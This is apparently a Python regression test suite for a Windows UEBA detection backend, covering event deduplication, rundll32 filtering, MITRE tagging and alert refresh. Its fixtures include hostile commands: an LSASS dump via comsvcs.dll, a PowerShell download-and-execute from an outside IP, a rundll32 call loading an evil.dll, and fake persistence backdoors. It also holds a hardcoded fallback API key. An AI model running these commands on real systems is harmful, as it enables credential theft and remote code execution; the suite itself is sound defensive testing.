"""
Regression Test Suite: Perbaikan Alert #456 (WIN-NEW-02 / andra).
Memverifikasi:
1. Anti-MITRE broadcast per baris attributed_commands, pemangkasan subtree duplikat,
   dan is_coordinated_chain hanya True bila >=2 taktik dalam 1 pohon proses / aset sensitif sama.
2. Deduplikasi Sysmon EID 1 vs Security EID 4688 (normalisasi PID hex/desimal & fallback perintah <=15s).
3. Filter rundll32.exe argument-aware (2 pola aman ketat vs daftar blokir LOLBin mutlak).
4. Pelepasan pemicu buta Wazuh rule 92032 & 92052 dari Tier-1 hard + boilerplate proxy Antigravity.
5. Pengecualian sempit persistensi resmi Edge AutoLaunch & PlatformExperiencesHelper_OnUnlock
   (sementara spoofing/backdoor & SCHTASKS UbtFrameworkService tetap non-bypassable).
6. Filter 4 domain tracker baru (gvt2.com, nelreports.net, scorecardresearch.com, azureedge.net),
   override win-new-02::andra -> Privileged_Staff, dan sinkronisasi AI Explainer saat UPSERT.
"""

from __future__ import annotations

import json
import os
import sys
import tempfile
import time
from pathlib import Path
from unittest.mock import patch

from fastapi.testclient import TestClient

ROOT_DIR = Path(__file__).resolve().parents[1]
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

from backend import database as db_mod
from backend import main as main_mod
from backend.baseline_lifecycle import CRITICAL_WAZUH_RULES, extract_critical_wazuh_rules
from backend.inference_engine import (
    UEBAInferenceEngine,
    apply_two_hop_attribution,
    check_hard_mitre_guard,
)
from backend.mitre_mapper import (
    dedupe_process_trees,
    map_forensic_to_mitre,
    map_single_command_to_mitre,
)
from backend.rules_registry import rules_registry
from backend.web_domain_filter import filter_display_web_domains
from collector.collector_wazuh import (
    CrossOSCollector,
    normalize_and_filter_web_domain,
    resolve_entity_profile,
)


def _win_rec(
    eid: str,
    eventdata: dict,
    *,
    channel: str = "Microsoft-Windows-Sysmon/Operational",
    rule_id: str = "67027",
    agent_name: str = "WIN-NEW-02",
    second: int = 10,
    minute: int = 5,
    hour: int = 10,
) -> str:
    return json.dumps({
        "timestamp": f"2026-12-30T{hour:02d}:{minute:02d}:{second:02d}.000+0800",
        "agent": {"id": "002", "name": agent_name},
        "rule": {"id": rule_id, "level": 5},
        "data": {"win": {
            "system": {"eventID": str(eid), "channel": channel},
            "eventdata": eventdata,
        }},
    })


def _eval_records(lines: list[str], rules_path: Path | None = None) -> tuple[dict, dict]:
    with tempfile.TemporaryDirectory() as td:
        col = CrossOSCollector(
            state_path=Path(td) / "state.json",
            rules_path=rules_path or (ROOT_DIR / "config" / "ueba_rules.json"),
        )
        for ln in lines:
            col.ingest_line(ln)
        assert col.open_buckets, "Tidak ada bucket terbentuk dari event uji"
        bkey = next(iter(col.open_buckets.keys()))
        payload, _ = col.build_evaluate_payload(col.open_buckets[bkey])
        return payload["features"], payload["forensic_evidence"]


def test_1_anti_mitre_broadcast_and_coordinated_chain(engine: UEBAInferenceEngine) -> None:
    # Subtree duplikat harus terpangkas
    deduped = dedupe_process_trees([
        {"root": "ueipoobecheck.exe", "path": "ueipoobecheck.exe -> schtasks.exe", "max_risk": "DANGEROUS", "mitre_ids": ["T1053.005"]},
        {"root": "svchost.exe", "path": "svchost.exe -> ueipoobecheck.exe -> schtasks.exe", "max_risk": "AMBIGUOUS", "mitre_ids": []},
    ])
    assert len(deduped) == 1
    assert deduped[0]["path"] == "svchost.exe -> ueipoobecheck.exe -> schtasks.exe"
    assert deduped[0]["max_risk"] == "DANGEROUS"
    assert "T1053.005" in deduped[0]["mitre_ids"]

    # Alert #456 style: 5 pohon acak berbeda + wazuh rules 92032/92052
    fe_456 = {
        "sample_command_lines": [
            'rundll32.exe "C:\\Program Files\\NVIDIA Corporation\\ShadowPlay\\nvspapi64.dll" #15 5632',
            "sc.exe query AcerQAAgentSvis",
            "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE",
            'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe --profile-directory=Default',
            'powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); python C:\\Users\\ANDRA\\script.py"',
        ],
        "triggered_wazuh_rules": ["92032", "92052", "67027"],
        "attributed_commands": [
            {"ts": "10:01:00", "process": "rundll32.exe", "parent": "nvcontainer.exe", "cmd": 'rundll32.exe "C:\\Program Files\\NVIDIA Corporation\\ShadowPlay\\nvspapi64.dll" #15 5632', "risk_level": "NOVEL", "triggered_features": ["unseen_process_count"]},
            {"ts": "10:02:00", "process": "sc.exe", "parent": "aqauserps.exe", "cmd": "sc.exe query AcerQAAgentSvis", "risk_level": "AMBIGUOUS", "triggered_features": ["recon_or_admin_cmd_count"]},
            {"ts": "10:03:00", "process": "schtasks.exe", "parent": "ueipoobecheck.exe", "cmd": "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE", "risk_level": "DANGEROUS", "triggered_features": ["recon_or_admin_cmd_count", "persistence_or_account_mod_count"]},
            {"ts": "10:04:00", "process": "msedge.exe", "parent": "explorer.exe", "cmd": 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', "risk_level": "NOVEL", "triggered_features": ["unseen_process_count"]},
            {"ts": "10:05:00", "process": "powershell.exe", "parent": "antigravity.exe", "cmd": 'powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); python C:\\Users\\ANDRA\\script.py"', "risk_level": "AMBIGUOUS", "triggered_features": ["recon_or_admin_cmd_count"]},
        ],
        "command_chains": {
            "process_trees": [
                {"root": "nvcontainer.exe", "path": "nvcontainer.exe -> rundll32.exe", "max_risk": "NOVEL", "mitre_ids": []},
                {"root": "aqauserps.exe", "path": "aqauserps.exe -> sc.exe", "max_risk": "AMBIGUOUS", "mitre_ids": []},
                {"root": "svchost.exe", "path": "svchost.exe -> ueipoobecheck.exe -> schtasks.exe", "max_risk": "DANGEROUS", "mitre_ids": []},
                {"root": "ueipoobecheck.exe", "path": "ueipoobecheck.exe -> schtasks.exe", "max_risk": "DANGEROUS", "mitre_ids": []},
                {"root": "explorer.exe", "path": "explorer.exe -> msedge.exe", "max_risk": "NOVEL", "mitre_ids": []},
                {"root": "antigravity.exe", "path": "antigravity.exe -> powershell.exe", "max_risk": "AMBIGUOUS", "mitre_ids": []},
            ]
        },
    }
    feats_456 = {"total_events": 120, "recon_or_admin_cmd_count": 3, "persistence_or_account_mod_count": 1}
    mitre_456 = map_forensic_to_mitre(fe_456, feats_456, "", os_type="windows")
    pred_456 = engine.evaluate_windows_v3_profiling(
        features_dict=feats_456, profile_baseline="Privileged_Staff", mitre_techniques=mitre_456, forensic_evidence=fe_456
    )
    out_456 = apply_two_hop_attribution(pred_456, mitre_456, fe_456, os_type="windows")
    by_proc = {c["process"]: c["mitre_ids"] for c in out_456["attributed_commands"]}
    for non_ps in ("rundll32.exe", "sc.exe", "schtasks.exe", "msedge.exe"):
        assert "T1059.001" not in by_proc.get(non_ps, []), f"T1059.001 bocor ke {non_ps}: {by_proc}"
        assert "T1082" not in by_proc.get(non_ps, []), f"T1082 bocor ke {non_ps}: {by_proc}"
    assert "T1053.005" in by_proc.get("schtasks.exe", []), by_proc
    assert out_456["command_chains"]["is_coordinated_chain"] is False, out_456["command_chains"]
    tree_paths = [t["path"] for t in out_456["command_chains"]["process_trees"]]
    assert "ueipoobecheck.exe -> schtasks.exe" not in tree_paths, tree_paths

    # Kontras: 1 pohon serangan terkoordinasi nyata (excel.exe -> powershell.exe -> whoami /all)
    fe_real = {
        "sample_command_lines": ["powershell.exe -EncodedCommand UwB0AGEAcgB0AA==", "whoami /all"],
        "triggered_wazuh_rules": ["67027"],
        "attributed_commands": [
            {"ts": "10:01:00", "process": "powershell.exe", "parent": "excel.exe", "cmd": "powershell.exe -EncodedCommand UwB0AGEAcgB0AA==", "triggered_features": ["encoded_or_lolbin_count", "hard_evasion_lolbin_count"], "risk_level": "DANGEROUS"},
            {"ts": "10:02:00", "process": "whoami.exe", "parent": "powershell.exe", "cmd": "whoami /all", "triggered_features": ["recon_or_admin_cmd_count"], "risk_level": "AMBIGUOUS"},
        ],
        "command_chains": {"process_trees": [{"root": "excel.exe", "path": "excel.exe -> powershell.exe", "max_risk": "DANGEROUS", "mitre_ids": []}]},
    }
    m_real = map_forensic_to_mitre(fe_real, {"total_events": 10, "encoded_or_lolbin_count": 1, "recon_or_admin_cmd_count": 1}, "", os_type="windows")
    p_real = engine.evaluate_windows_v3_profiling(
        features_dict={"total_events": 10, "encoded_or_lolbin_count": 1, "recon_or_admin_cmd_count": 1},
        profile_baseline="General_Staff", mitre_techniques=m_real, forensic_evidence=fe_real,
    )
    out_real = apply_two_hop_attribution(p_real, m_real, fe_real, os_type="windows")
    assert out_real["command_chains"]["is_coordinated_chain"] is True, out_real["command_chains"]
    assert len(out_real["command_chains"]["tactic_sequence"]) >= 2, out_real["command_chains"]


def test_2_dedup_eid1_vs_eid4688() -> None:
    lines_dup = [
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\andra",
                "image": "C:\\Windows\\System32\\SCHTASKS.exe",
                "parentImage": "C:\\Windows\\System32\\UeipOobeCheck.exe",
                "processId": "19944",
                "parentProcessId": "4112",
                "commandLine": "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE",
            },
            second=10,
        ),
        # Selisih 8 detik + PID format hex (0x4cac != 19944 -> fallback proc+cmd <=15s)
        _win_rec(
            "4688",
            {
                "subjectUserName": "andra",
                "newProcessName": "C:\\Windows\\System32\\SCHTASKS.exe",
                "parentProcessName": "C:\\Windows\\System32\\UeipOobeCheck.exe",
                "newProcessId": "0x4cac",
                "parentProcessId": "0x1010",
                "commandLine": "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE",
            },
            channel="Security",
            rule_id="60107",
            second=18,
        ),
        # Sama PID beda format: 19008 == 0x4a40
        _win_rec(
            "1",
            {
                "user": "WIN-NEW-02\\andra",
                "image": "C:\\Windows\\System32\\sc.exe",
                "parentImage": "C:\\Program Files\\Acer\\aqauserps.exe",
                "processId": "19008",
                "commandLine": "sc.exe query AcerSvc",
            },
            second=20,
        ),
        _win_rec(
            "4688",
            {
                "subjectUserName": "andra",
                "newProcessName": "C:\\Windows\\System32\\sc.exe",
                "newProcessId": "0x4a40",
                "commandLine": "sc.exe query AcerSvc",
            },
            channel="Security",
            rule_id="60107",
            second=25,
        ),
    ]
    feats, fe = _eval_records(lines_dup)
    assert feats["total_events"] == 2, feats
    assert feats["recon_or_admin_cmd_count"] == 2, feats
    assert len(fe["attributed_commands"]) == 2, fe["attributed_commands"]
    sch_cmds = [c for c in fe["attributed_commands"] if c["process"] == "schtasks.exe"]
    assert len(sch_cmds) == 1, sch_cmds
    assert len([t for t in fe["command_chains"]["process_trees"] if "schtasks.exe" in t["path"].lower()]) == 1

    # Fallback: host tanpa Sysmon EID 1 tetap menerima EID 4688
    lines_4688_only = [
        _win_rec(
            "4688",
            {
                "subjectUserName": "andra",
                "newProcessName": "C:\\Windows\\System32\\SCHTASKS.exe",
                "newProcessId": "0x4cac",
                "commandLine": "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE",
            },
            channel="Security",
            rule_id="60107",
            second=10,
        ),
    ]
    feats_fb, _ = _eval_records(lines_4688_only)
    assert feats_fb["total_events"] == 1 and feats_fb["recon_or_admin_cmd_count"] == 1, feats_fb


def test_3_rundll32_argument_aware(engine: UEBAInferenceEngine) -> None:
    safe_shell = [
        _win_rec("1", {
            "user": "WIN-NEW-02\\andra",
            "parentImage": "C:\\Windows\\System32\\svchost.exe",
            "image": "C:\\Windows\\System32\\rundll32.exe",
            "commandLine": "rundll32.exe C:\\WINDOWS\\System32\\shell32.dll,SHCreateLocalServerRunDll {9aa46009-3ce0-458a-a354-715610a075e6} -Embedding",
        })
    ]
    f1, fe1 = _eval_records(safe_shell)
    assert fe1["hard_evasion_lolbin_count"] == 0, fe1
    assert f1["encoded_or_lolbin_count"] == 0, f1
    assert f1["recon_or_admin_cmd_count"] == 0, f1

    safe_nv = [
        _win_rec("1", {
            "user": "WIN-NEW-02\\andra",
            "parentImage": "C:\\Program Files\\NVIDIA Corporation\\NvContainer\\nvcontainer.exe",
            "image": "C:\\Windows\\System32\\rundll32.exe",
            "commandLine": 'rundll32.exe "C:\\Program Files\\NVIDIA Corporation\\ShadowPlay\\nvspapi64.dll" #15 5632',
        })
    ]
    f2, fe2 = _eval_records(safe_nv)
    assert fe2["hard_evasion_lolbin_count"] == 0, fe2
    assert f2["encoded_or_lolbin_count"] == 0, f2
    assert f2["recon_or_admin_cmd_count"] == 0, f2

    for bad_label, parent_img, bad_cmd in [
        ("comsvcs", "C:\\Windows\\System32\\cmd.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 lsass.dmp full"),
        ("public", "C:\\Windows\\explorer.exe", "rundll32.exe C:\\Users\\Public\\evil.dll,Entry"),
        ("office_parent", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", 'rundll32.exe "C:\\Program Files\\Vendor\\plugin.dll" Run'),
    ]:
        fb, feb = _eval_records([
            _win_rec("1", {
                "user": "WIN-NEW-02\\andra",
                "parentImage": parent_img,
                "image": "C:\\Windows\\System32\\rundll32.exe",
                "commandLine": bad_cmd,
            })
        ])
        assert feb["hard_evasion_lolbin_count"] >= 1, f"{bad_label} gagal terdeteksi: {feb}"
        mb = map_forensic_to_mitre(feb, fb, "", os_type="windows")
        res = engine.evaluate_windows_v3_profiling(features_dict=fb, profile_baseline="Privileged_Staff", mitre_techniques=mb, forensic_evidence=feb)
        assert res["hybrid_ensemble"]["severity"] in {"WARNING", "CRITICAL"}, f"{bad_label}: {res['hybrid_ensemble']}"


def test_4_proxy_boilerplate_and_rules_92032_92052(engine: UEBAInferenceEngine) -> None:
    assert "92032" not in CRITICAL_WAZUH_RULES
    assert extract_critical_wazuh_rules(["92032"], failed_val=0, bf_threshold=3) == []

    proxy_cmd = 'powershell.exe -Command "[System.Net.WebRequest]::DefaultWebProxy = New-Object System.Net.WebProxy($env:HTTP_PROXY); python C:\\Users\\ANDRA\\project\\script.py"'
    m_proxy = map_forensic_to_mitre(
        {"sample_command_lines": [proxy_cmd], "triggered_wazuh_rules": ["92032"]},
        {"total_events": 10}, "", os_type="windows",
    )
    assert not any(m["technique_id"] == "T1059.001" and m.get("guard_tier") == "hard" for m in m_proxy), m_proxy

    bypass_local = "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\ANDRA\\docs\\update_word_tocs.ps1"
    m_bypass = map_forensic_to_mitre(
        {"sample_command_lines": [bypass_local], "triggered_wazuh_rules": ["92032"]},
        {"total_events": 10}, "", os_type="windows",
    )
    t_byp = [m for m in m_bypass if m["technique_id"] == "T1059.001"]
    assert t_byp and t_byp[0]["guard_tier"] == "context_sensitive", m_bypass
    blocked_byp, reasons_byp = check_hard_mitre_guard(t_byp, {"sample_command_lines": [bypass_local], "triggered_wazuh_rules": ["92032"]}, {"total_events": 10})
    assert not blocked_byp, (blocked_byp, reasons_byp)

    for hard_cmd in [
        "powershell.exe -EncodedCommand UwB0AGEAcgB0AA==",
        "powershell.exe -Command \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.1/p.ps1')\"",
    ]:
        mh = map_single_command_to_mitre(hard_cmd, os_type="windows", process_name="powershell.exe")
        th = [m for m in mh if m["technique_id"] == "T1059.001"]
        assert th and th[0]["guard_tier"] == "hard", f"{hard_cmd} => {mh}"

    # T1082 tunggal (dengan 92052 maupun systeminfo) tidak hard dan mentok NOTICE
    m_92052 = map_forensic_to_mitre(
        {"sample_command_lines": ["whoami /user"], "triggered_wazuh_rules": ["92052"]},
        {"total_events": 5}, "", os_type="windows",
    )
    assert not any(m["technique_id"] == "T1082" for m in m_92052), m_92052
    m_sysinfo = map_forensic_to_mitre(
        {"sample_command_lines": ["systeminfo.exe"], "triggered_wazuh_rules": ["92052"]},
        {"total_events": 5, "recon_or_admin_cmd_count": 1}, "", os_type="windows",
    )
    t1082 = [m for m in m_sysinfo if m["technique_id"] == "T1082"]
    assert t1082 and t1082[0]["guard_tier"] == "context_sensitive", m_sysinfo
    r_1082 = engine.evaluate_windows_v3_profiling(
        features_dict={"total_events": 5, "recon_or_admin_cmd_count": 1},
        profile_baseline="Privileged_Staff", mitre_techniques=m_sysinfo,
    )
    assert r_1082["hybrid_ensemble"]["severity"] == "NOTICE", r_1082["hybrid_ensemble"]
    assert 65.0 <= r_1082["hybrid_ensemble"]["combined_risk_score"] <= 78.4, r_1082["hybrid_ensemble"]


def test_5_narrow_official_persistence_exclusions() -> None:
    # Edge AutoLaunch oleh msedge.exe resmi -> 0 (bucket kosong tersaring penuh)
    with tempfile.TemporaryDirectory() as td:
        col = CrossOSCollector(state_path=Path(td) / "s.json", rules_path=ROOT_DIR / "config" / "ueba_rules.json")
        col.ingest_line(_win_rec("13", {
            "user": "WIN-NEW-02\\andra",
            "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            "targetObject": "HKU\\S-1-5-21\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\MicrosoftEdgeAutoLaunch_ABC123",
        }))
        assert not col.open_buckets, "Edge AutoLaunch resmi seharusnya tersaring!"

        col.ingest_line(_win_rec("4698", {
            "subjectUserName": "andra",
            "taskName": "\\PlatformExperiencesHelper_OnUnlock",
        }, channel="Security", rule_id="60109"))
        assert not col.open_buckets, "PlatformExperiencesHelper_OnUnlock seharusnya tersaring!"

    # Spoofing C:\Temp\msedge.exe & powershell.exe -> WAJIB T1547.001
    for spoof_img in ("C:\\Temp\\msedge.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"):
        f_sp, fe_sp = _eval_records([
            _win_rec("13", {
                "user": "WIN-NEW-02\\andra",
                "image": spoof_img,
                "targetObject": "HKU\\S-1-5-21\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\MicrosoftEdgeAutoLaunch_ABC123",
            })
        ])
        assert f_sp["persistence_or_account_mod_count"] >= 1, f_sp
        m_sp = map_forensic_to_mitre(fe_sp, f_sp, "", os_type="windows")
        assert any(m["technique_id"] == "T1547.001" for m in m_sp), m_sp

    # Task backdoor lain -> WAJIB T1053.005
    f_bd, fe_bd = _eval_records([
        _win_rec("4698", {"subjectUserName": "andra", "taskName": "\\UpdaterBackdoor"}, channel="Security", rule_id="60109")
    ])
    assert f_bd["persistence_or_account_mod_count"] >= 1, f_bd
    m_bd = map_forensic_to_mitre(fe_bd, f_bd, "", os_type="windows")
    assert any(m["technique_id"] == "T1053.005" for m in m_bd), m_bd

    # SCHTASKS OEM Acer tetap non-bypassable T1053.005
    m_acer = map_single_command_to_mitre("SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE", os_type="windows", process_name="schtasks.exe")
    assert any(m["technique_id"] == "T1053.005" and m["guard_tier"] == "hard" for m in m_acer), m_acer


def test_6_tracker_domains_override_and_ai_upsert_refresh() -> None:
    for d in ("gvt2.com", "nelreports.net", "scorecardresearch.com", "azureedge.net"):
        assert normalize_and_filter_web_domain(f"sub.{d}") is None, d
    cleaned = filter_display_web_domains(["github.com", "gvt2.com", "nelreports.net", "scorecardresearch.com", "azureedge.net", "canva.com"])
    assert cleaned == ["github.com", "canva.com"], cleaned

    rules_registry.load(force=True)
    prof_name, prof_src = resolve_entity_profile("windows", "andra", agent_id="WIN-NEW-02", entity_roles=rules_registry.get_entity_roles())
    assert prof_name == "Privileged_Staff" and prof_src == "config_rule", (prof_name, prof_src)

    # AI Explainer UPSERT refresh test
    with tempfile.TemporaryDirectory() as td:
        tmp_db = Path(td) / "test_ai_sync.db"
        db_mod.init_db(tmp_db)
        api_key = os.getenv("UEBA_API_KEY", "ueba-soc-2026-secret")

        def _fake_llm(*, pred, **kwargs):
            te = (pred.get("explainability_mad") or [{}])[0].get("observed_value")
            return f"AI summary events={kwargs['forensic'].get('sample_command_lines', [''])[0]}", "llm:mock"

        with (
            patch.object(main_mod, "DB_PATH", tmp_db),
            patch.object(db_mod, "DB_PATH", tmp_db),
            patch.object(main_mod, "dispatch_alert_background", return_value=None),
            patch.object(main_mod, "investigate_and_explain_alert", side_effect=_fake_llm),
        ):
            client = TestClient(main_mod.app)
            hdr = {"X-API-Key": api_key}

            def _post(total_ev: int, sample_cmd: str):
                return client.post(
                    "/api/v1/detect/evaluate",
                    headers=hdr,
                    json={
                        "window_start": "2026-12-30T10:00:00+08:00",
                        "window_end": "2026-12-30T11:00:00+08:00",
                        "agent_id": "WIN-NEW-02",
                        "os_type": "windows",
                        "feature_schema": "v3.0_18f",
                        "user_id": "andra",
                        "profile_baseline": "Privileged_Staff",
                        "host": "WIN-NEW-02",
                        "features": {
                            "total_events": total_ev, "logon_count": 1, "privileged_logon_count": 1, "failed_logon_count": 0,
                            "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.5, "unique_processes": 5,
                            "unique_targets": 2, "recon_or_admin_cmd_count": 1, "object_access_denied_count": 0,
                            "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 0,
                            "persistence_or_account_mod_count": 1, "encoded_or_lolbin_count": 0, "unseen_process_count": 0,
                        },
                        "forensic_evidence": {
                            "sample_command_lines": [sample_cmd],
                            "triggered_wazuh_rules": ["67027"],
                        },
                        "trigger_alert": True,
                        "enable_llm_explainer": True,
                    },
                )

            r1 = _post(1000, "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE #1")
            assert r1.status_code == 200, r1.text
            assert r1.json()["integrations"]["telegram_status"] == "DISPATCHED_ASYNC", r1.json()

            # Lonjakan kecil (+50 event = 5%) -> tetap ALREADY_ALERTED_FOR_WINDOW
            r2 = _post(1050, "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE #2")
            assert r2.status_code == 200, r2.text
            assert r2.json()["integrations"]["telegram_status"] == "ALREADY_ALERTED_FOR_WINDOW", r2.json()

            # Set generated_at_ts 10 menit lalu agar cooldown terpenuhi, lalu lonjakan +400 event (40% >= 25% & >= 200)
            snap = db_mod.fetch_existing_eval_ai_meta("WIN-NEW-02", "andra", "2026-12-30T10:00:00+08:00", db_path=tmp_db)
            assert snap and snap["ai_sync_meta"], snap
            db_mod.save_evaluation_ai_sync_meta(
                snap["evaluation_id"],
                {**snap["ai_sync_meta"], "generated_at_ts": time.time() - 600},
                db_path=tmp_db,
            )
            r3 = _post(1400, "SCHTASKS.exe /CHANGE /TN UbtFrameworkService /ENABLE #3")
            assert r3.status_code == 200, r3.text
            assert r3.json()["integrations"]["telegram_status"] == "AI_REFRESH_QUEUED_FOR_WINDOW", r3.json()
            al = db_mod.get_latest_alert_for_evaluation(snap["evaluation_id"], db_path=tmp_db)
            assert al and "#3" in str(al.get("ai_explanation_text") or ""), al


if __name__ == "__main__":
    eng = UEBAInferenceEngine()
    eng.load()
    test_1_anti_mitre_broadcast_and_coordinated_chain(eng)
    test_2_dedup_eid1_vs_eid4688()
    test_3_rundll32_argument_aware(eng)
    test_4_proxy_boilerplate_and_rules_92032_92052(eng)
    test_5_narrow_official_persistence_exclusions()
    test_6_tracker_domains_override_and_ai_upsert_refresh()
    print("[PASS] Seluruh 6 uji regresi Alert #456 lulus 100%.")
